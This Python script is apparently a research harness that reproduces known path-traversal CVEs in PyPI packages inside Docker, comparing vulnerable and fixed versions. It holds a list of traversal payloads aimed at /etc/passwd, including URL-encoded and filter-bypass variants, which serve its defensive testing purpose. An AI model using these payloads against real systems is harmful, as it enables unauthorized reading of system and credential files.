"""Best-effort GENERIC end-to-end driver for PyPI path-traversal cases.

Goal: push the PyPI end-to-end count up on the largest bounded class (path
traversal, 51 ready cases) WITHOUT a per-package hand-written witness. The driver
has a limited reach: it can only drive path-sink functions that are directly
callable (module-level functions / staticmethods that take a path argument). Web
routes and handlers that need a running app are reported as not-driven, not hidden.

Per case, inside python:3.11-slim (network only for pip, then the drive is local):
  1. pip install pkg==version
  2. import the patched module (file path -> dotted module)
  3. collect candidate callables (the def names in the patch hunks) that are
     module-level functions or staticmethods with a path-like positional arg
  4. call each with traversal payloads aimed at /etc/passwd (marker 'root:')
  5. a leak on the VULNERABLE version + NO leak on the FIXED version == differential PoV

Outcome vocabulary: reproduced | no_leak | no_callable |
import_error | install_error | needs_instance_or_server | timeout.

Run from the repository root:
    python -m deltapov.pypi_probe.pathtrav_generic_driver            # all 51
    python -m deltapov.pypi_probe.pathtrav_generic_driver CVE-... CVE-...  # subset
"""
import json
import re
import subprocess
import sys
from pathlib import Path

DATASET = Path(__file__).resolve().parents[2] / "dataset" / "pypi"
_OUT = Path(__file__).resolve().parents[2] / "results" / "pypi"

MARKER = "root:"
PAYLOADS = [
    "../../../../../../../../etc/passwd",
    "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "....//....//....//....//etc/passwd",
    "/etc/passwd",
    "../" * 12 + "etc/passwd",
]


def module_from_file(path: str) -> str | None:
    if not path.endswith(".py"):
        return None
    p = path[:-3]
    for pref in ("src/", "lib/"):
        if p.startswith(pref):
            p = p[len(pref):]
    if p.endswith("/__init__"):
        p = p[: -len("/__init__")]
    return p.replace("/", ".")


def analyze(entry: Path):
    diff = (entry / "patch.diff").read_text(encoding="utf-8", errors="replace")
    files = [l[6:].strip() for l in diff.splitlines() if l.startswith("+++ b/")]
    mods = [m for m in (module_from_file(f) for f in files)
            if m and "test" not in m.lower()]
    defs = re.findall(r"@@[^@]*@@\s*(?:async\s+)?(?:class\s+\w+.*?)?def\s+(\w+)", diff)
    defs += re.findall(r"^[+ ]\s*(?:async\s+)?def\s+(\w+)\s*\(",
                       "\n".join(l for l in diff.splitlines() if l[:1] in " +"), re.M)
    cands = list(dict.fromkeys(d for d in defs if not d.startswith("test")))
    return list(dict.fromkeys(mods)), cands[:8]


# Inner probe: runs INSIDE the container. Parameterised by MODULES/CANDS/PAYLOADS.
# Prints exactly one 'POV_RESULT:' line. Broad except everywhere — a package that
# explodes on import is a no-leak outcome, not a crash of the batch.
_PROBE = r'''
import importlib, inspect, sys, os, tempfile
MODULES = %(mods)r
CANDS = %(cands)r
PAYLOADS = %(payloads)r
MARKER = %(marker)r

def reads_marker(v):
    try:
        if v is None: return False
        if isinstance(v, bytes): return MARKER.encode() in v
        if isinstance(v, str):
            if MARKER in v: return True
            if os.path.isabs(v) or v.endswith("passwd"):
                try:
                    with open(v, "r", errors="ignore") as f: return MARKER in f.read()
                except Exception: return False
        # file-like
        rd = getattr(v, "read", None)
        if callable(rd):
            try:
                d = rd()
                return (MARKER.encode() in d) if isinstance(d, bytes) else (MARKER in str(d))
            except Exception: return False
    except Exception:
        return False
    return False

def collect(mod):
    out = []
    for name in CANDS:
        obj = getattr(mod, name, None)
        if inspect.isfunction(obj): out.append((name, obj))
    for cn in dir(mod):
        try: c = getattr(mod, cn)
        except Exception: continue
        if inspect.isclass(c):
            for name in CANDS:
                m = c.__dict__.get(name)
                if isinstance(m, staticmethod):
                    out.append((cn+"."+name, m.__func__))
    return out

def try_call(fn):
    try: sig = inspect.signature(fn)
    except Exception: return False
    params = [p for p in sig.parameters.values()
              if p.kind in (p.POSITIONAL_ONLY, p.POSITIONAL_OR_KEYWORD)]
    required = [p for p in params if p.default is inspect._empty]
    if not params or len(required) > 3:   # too complex to fill generically
        return "skip"
    tmp = tempfile.mkdtemp()
    for payload in PAYLOADS:
        for pos in range(min(len(params), 3)):
            args = []
            for i, p in enumerate(params[:max(pos+1, len(required))]):
                args.append(payload if i == pos else tmp)
            try:
                v = fn(*args)
                if reads_marker(v): return True
            except Exception:
                continue
    return False

any_callable = False
for modname in MODULES:
    try: mod = importlib.import_module(modname)
    except Exception as e:
        print("PROBE_NOTE import_fail %%s: %%s" %% (modname, str(e)[:80])); continue
    for tname, fn in collect(mod):
        r = try_call(fn)
        if r == "skip": continue
        any_callable = True
        if r is True:
            print("POV_RESULT: SUCCESS via %%s" %% tname); sys.exit(0)
print("POV_RESULT: %%s" %% ("NO_LEAK" if any_callable else "NO_CALLABLE"))
'''


def run_case_version(pkg, version, mods, cands):
    probe = _PROBE % {"mods": mods, "cands": cands, "payloads": PAYLOADS, "marker": MARKER}
    cmd = ["docker", "run", "-i", "--rm", "python:3.11-slim", "sh", "-c",
           f"pip install --quiet {pkg}=={version} 2>/dev/null && python - "]
    try:
        r = subprocess.run(cmd, input=probe, capture_output=True, text=True, timeout=300)
    except subprocess.TimeoutExpired:
        return "timeout", ""
    out = r.stdout + r.stderr
    res = next((l.split("POV_RESULT:")[1].strip()
                for l in out.splitlines() if "POV_RESULT:" in l), None)
    if res is None:
        if "No matching distribution" in out or "Could not find" in out or "ERROR:" in out:
            return "install_error", out[-160:]
        return "import_error", out[-160:]
    if res.startswith("SUCCESS"):
        return "leak", res
    if res == "NO_CALLABLE":
        return "no_callable", ""
    return "no_leak", ""


def main() -> int:
    want = [a for a in sys.argv[1:] if not a.startswith("-")]
    cases = []
    for d in sorted(DATASET.iterdir()):
        if not (d / "advisory.json").exists():
            continue
        adv = json.loads((d / "advisory.json").read_text(encoding="utf-8"))
        if adv.get("vuln_type") != "path_traversal":
            continue
        if not (adv.get("version") and adv.get("fixed_version")):
            continue
        if want and adv["cve_id"] not in want:
            continue
        cases.append((d, adv))

    rows = []
    for d, adv in cases:
        pkg, vv, fv = adv["package"], adv["version"], adv["fixed_version"]
        mods, cands = analyze(d)
        row = {"cve": adv["cve_id"], "package": pkg, "vuln": vv, "fixed": fv,
               "modules": mods, "candidates": cands}
        if not mods or not cands:
            row["outcome"] = "no_entry_in_patch"; rows.append(row)
            print(f"{adv['cve_id']:18s} {pkg:16s} -> no_entry_in_patch", flush=True)
            continue
        v_state, v_note = run_case_version(pkg, vv, mods, cands)
        row["vuln_state"] = v_state
        if v_state == "leak":
            f_state, _ = run_case_version(pkg, fv, mods, cands)
            row["fixed_state"] = f_state
            row["outcome"] = "reproduced" if f_state != "leak" else "leaks_both"
            row["via"] = v_note
        else:
            row["outcome"] = v_state
        rows.append(row)
        print(f"{adv['cve_id']:18s} {pkg:16s} vuln={v_state:14s} -> {row['outcome']}", flush=True)

    from collections import Counter
    funnel = Counter(r["outcome"] for r in rows)
    n = len(rows)
    repro = funnel.get("reproduced", 0)
    summary = {"n_attempted": n, "reproduced": repro, "funnel": dict(funnel), "rows": rows}
    _OUT.mkdir(parents=True, exist_ok=True)
    (_OUT / "pathtrav_generic.json").write_text(json.dumps(summary, indent=2), encoding="utf-8")

    md = ["# PyPI path-traversal — best-effort generic end-to-end driver\n",
          f"Attempted {n} path-traversal cases (version+fixed present). No per-package "
          "witness: a generic driver imports the patched module, calls the patched "
          "function with traversal payloads aimed at /etc/passwd, and takes a leak on "
          "the vulnerable version + no leak on the fix as a differential PoV.\n",
          f"**Reproduced end-to-end: {repro}/{n}.**\n", "## Funnel (honest outcomes)\n",
          "| outcome | n |", "|---|---|"]
    for k, v in funnel.most_common():
        md.append(f"| {k} | {v} |")
    md += ["", "## Reproduced cases\n", "| case | package | vuln->fixed | via |",
           "|------|---------|-------------|-----|"]
    for r in rows:
        if r["outcome"] == "reproduced":
            md.append(f"| {r['cve']} | {r['package']} | {r['vuln']}->{r['fixed']} | {r.get('via','')} |")
    md.append("\nOutcomes other than `reproduced` are honest limits, not hidden: "
              "`no_callable`/`no_entry_in_patch` = the sink is a web route or needs an "
              "instance the generic driver does not build; `install_error` = the pinned "
              "old version does not build on py3.11; `no_leak` = the driver reached the "
              "function but the payload set did not escape. Per-package witnesses would "
              "lift several of these — that work has not been done.\n")
    (_OUT / "pathtrav_generic.md").write_text("\n".join(md) + "\n", encoding="utf-8")
    print(f"\nReproduced {repro}/{n}. Funnel: {dict(funnel)}")
    print(f"[written] {_OUT/'pathtrav_generic.md'}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
